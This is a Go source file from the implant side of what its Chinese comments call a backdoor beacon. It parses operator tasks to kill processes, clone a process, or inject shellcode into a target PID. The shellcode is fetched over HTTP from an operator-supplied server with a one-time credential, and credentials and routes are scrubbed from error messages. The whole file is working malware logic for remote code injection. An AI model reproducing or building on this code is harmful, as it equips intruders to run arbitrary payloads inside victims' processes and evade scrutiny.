package main

// 本文件是 0xA3 / 0xB4 / 0xAA 的后门侧实现（平台无关部分）。
//
//   - 0xAA 终止进程：内容为十进制 PID；先过 §10 的自保护护栏再调用平台终止入口；
//   - 0xA3 进程克隆 / 0xB4 分段注入：五段内容（地址|HTTP拉取路由|一次性凭据|PID|sha256），
//     仅 Windows x64 真正实现：拉取载荷 → 校验 sha256 → 解码；PE 映像走反射加载
//     （Windows 7 可用），旧版 donut shellcode 走兼容路径。
//
// 平台差异全部收在 procops_windows.go / procops_unix.go：本文件只做解析、护栏、
// 取件编排与结果组织，保证两种 GOOS 都能编译（非 Windows 上 0xA3/0xB4 如实回报
// 「不支持该功能」）。
//
// 纪律（sdk/spec/beacon-development.md §3.4 / §10）：
//   - 凭据 / 路由 / sha256 不得出现在结果正文与错误信息里，失败只描述原因；
//   - 先拉取校验、后注入：拉取环节的任何失败都不会触碰目标进程；
//   - 自保护 PID：后门自身、Windows 0/4、Linux 1 一律拒绝。

import (
	"errors"
	"fmt"
	"os"
	"runtime"
	"strings"

	"xuantong/tcpproto"
)

// maxProcessPID 是 PID 的平台取值上限：Windows 的 PID 是 32 位值，但实际分配
// 不会达到 2^31；超过部分一律拒绝，避免 uint32 截断后误伤别的进程。
const maxProcessPID = 1<<31 - 1

// errProcessInjectUnsupported 是「本平台不支持 0xA3/0xB4」的哨兵错误：
// 调用方据此回 StatusUnsupported（而不是 StatusError）。
var errProcessInjectUnsupported = errors.New("平台不支持")

// newProcResult 构造带令牌与当前 sleep 的初始回执。
func newProcResult(b *beacon, task tcpproto.Task) tcpproto.Result {
	return tcpproto.Result{
		TaskID: task.ID, Token: task.Token, Status: tcpproto.StatusOK,
		Sleep: uint16(b.sleepSeconds()),
	}
}

// executeProcessKill 处理 0xAA：终止指定 PID。
//
// 护栏先于终止动作：拒绝自身 PID、Windows 0/4、Linux 1 与非法 PID；
// 成功回报「已终止进程 PID <pid>」，失败回 StatusError + 可读原因。
func (b *beacon) executeProcessKill(task tcpproto.Task) tcpproto.Result {
	res := newProcResult(b, task)
	pid, err := parseKillPID(string(task.Content), os.Getpid(), runtime.GOOS)
	if err != nil {
		return failed(res, err)
	}
	if err := terminateProcess(pid); err != nil {
		return failed(res, err)
	}
	res.Output = []byte(fmt.Sprintf("已终止进程 PID %d", pid))
	return res
}

// executeProcessClone 处理 0xA3：以模板进程映像克隆新进程并注入 shellcode。
func (b *beacon) executeProcessClone(task tcpproto.Task) tcpproto.Result {
	res := newProcResult(b, task)
	pt, err := preparePayloadTask(task, tcpproto.TaskProcessClone)
	if err != nil {
		return processTaskError(res, err)
	}
	payload, err := fetchPayload(pt.fetch)
	if err != nil {
		return failed(res, err)
	}
	if err := cloneAndInject(pt.pid, payload); err != nil {
		return failed(res, fmt.Errorf("进程克隆失败：%w", err))
	}
	res.Output = []byte("进程克隆成功，已向克隆进程注入 Shellcode")
	return res
}

// executeProcessInject 处理 0xB4：把 shellcode 注入目标 PID 进程。
func (b *beacon) executeProcessInject(task tcpproto.Task) tcpproto.Result {
	res := newProcResult(b, task)
	pt, err := preparePayloadTask(task, tcpproto.TaskProcessInject)
	if err != nil {
		return processTaskError(res, err)
	}
	payload, err := fetchPayload(pt.fetch)
	if err != nil {
		return failed(res, err)
	}
	if err := injectShellcode(pt.pid, payload); err != nil {
		return failed(res, fmt.Errorf("注入 PID %d 失败：%w", pt.pid, err))
	}
	res.Output = []byte(fmt.Sprintf("已向 PID %d 进程内注入 Shellcode", pt.pid))
	return res
}

// processInjectUnsupportedReason 返回本平台不支持 0xA3/0xB4 的可读原因。
func processInjectUnsupportedReason() string {
	return fmt.Sprintf("0xA3/0xB4 仅支持 windows/amd64 与 windows/386（当前 %s/%s）", runtime.GOOS, runtime.GOARCH)
}

// processTaskError 把 0xA3/0xB4 的前置失败归一成回执：不支持平台回 unsupported，
// 其余（段数不足 / 护栏拒绝等）回 error。
func processTaskError(res tcpproto.Result, err error) tcpproto.Result {
	if errors.Is(err, errProcessInjectUnsupported) {
		return procUnsupported(res, processInjectUnsupportedReason())
	}
	return failed(res, err)
}

// procUnsupported 构造「不支持该功能」回执：状态 unsupported，正文带可读原因。
func procUnsupported(res tcpproto.Result, reason string) tcpproto.Result {
	res.Status = tcpproto.StatusUnsupported
	res.Output = []byte(tcpproto.UnsupportedNotice + "：" + reason)
	return res
}

// payloadTask 是 0xA3 / 0xB4 五段内容的解析结果（含通过护栏的目标 PID）。
type payloadTask struct {
	fetch tcpproto.PayloadFetch
	pid   int
}

// preparePayloadTask 做 0xA3/0xB4 的统一前置：平台能力 → 五段解析 → PID 护栏。
//
// 这是「拉取之前」唯一的入口：护栏不通过就绝不会发起任何网络请求，
// 更不会触碰目标进程。
func preparePayloadTask(task tcpproto.Task, taskType string) (payloadTask, error) {
	if !processInjectSupported() {
		return payloadTask{}, fmt.Errorf("%w：%s", errProcessInjectUnsupported, processInjectUnsupportedReason())
	}
	return parsePayloadTask(string(task.Content), taskType, os.Getpid(), runtime.GOOS)
}

// parsePayloadTask 解析 0xA3 / 0xB4 的五段内容并做护栏校验。
func parsePayloadTask(content, taskType string, self int, goos string) (payloadTask, error) {
	pf, err := tcpproto.ParsePayloadFetch(content)
	if err != nil {
		return payloadTask{}, err
	}
	if strings.TrimSpace(pf.Server) == "" {
		return payloadTask{}, fmt.Errorf("%s 第 1 段（数据面地址）为空", taskType)
	}
	if strings.TrimSpace(pf.Route) == "" {
		return payloadTask{}, fmt.Errorf("%s 第 2 段（HTTP 拉取路由）为空", taskType)
	}
	if _, ok := fsCredentialKey(pf.Credential); !ok {
		return payloadTask{}, fmt.Errorf("%s 第 3 段（凭据）不是 32 位十六进制", taskType)
	}
	if strings.TrimSpace(pf.SHA256) == "" {
		return payloadTask{}, fmt.Errorf("%s 第 5 段（载荷 sha256）为空", taskType)
	}
	pid, err := pf.PIDInt()
	if err != nil {
		return payloadTask{}, err
	}
	if err := selfProtectPID(pid, self, goos); err != nil {
		return payloadTask{}, err
	}
	return payloadTask{fetch: pf, pid: pid}, nil
}

// parseKillPID 解析 0xAA 的十进制 PID 并过自保护护栏。
func parseKillPID(content string, self int, goos string) (int, error) {
	pid, err := tcpproto.PID(content)
	if err != nil {
		return 0, err
	}
	if err := selfProtectPID(pid, self, goos); err != nil {
		return 0, err
	}
	return pid, nil
}

// selfProtectPID 是 0xAA / 0xA3 / 0xB4 共用的自保护护栏（MUST 级，§10）：
// 拒绝后门自身进程、Windows 的 0/4 与 Linux 的 1，以及超出平台取值范围的 PID。
func selfProtectPID(pid, self int, goos string) error {
	if pid <= 0 {
		return fmt.Errorf("PID 非法：%d", pid)
	}
	if pid > maxProcessPID {
		return fmt.Errorf("PID 超出平台取值范围：%d", pid)
	}
	if pid == self {
		return fmt.Errorf("拒绝操作后门自身进程（PID %d）", pid)
	}
	if pid == 4 && goos == "windows" {
		return fmt.Errorf("拒绝操作系统关键进程（PID 4）")
	}
	if pid == 1 && goos != "windows" {
		return fmt.Errorf("拒绝 init/systemd 进程（PID 1）")
	}
	return nil
}

// fetchPayload 拉取并校验 0xA3/0xB4 的载荷。
// 失败文本只描述阶段，且抹掉凭据 / 路由原文（拉取层已抹一次，这里再兜一道）。
func fetchPayload(pf tcpproto.PayloadFetch) ([]byte, error) {
	data, err := pullPayload(pf.Server, pf.Route, pf.Credential, pf.SHA256, maxPayloadHexBytes)
	if err != nil {
		secrets := append([]string{pf.Credential}, payloadRouteSecrets(pf.Route)...)
		return nil, fmt.Errorf("拉取载荷失败：%s", redactPayloadText(err.Error(), secrets...))
	}
	return data, nil
}
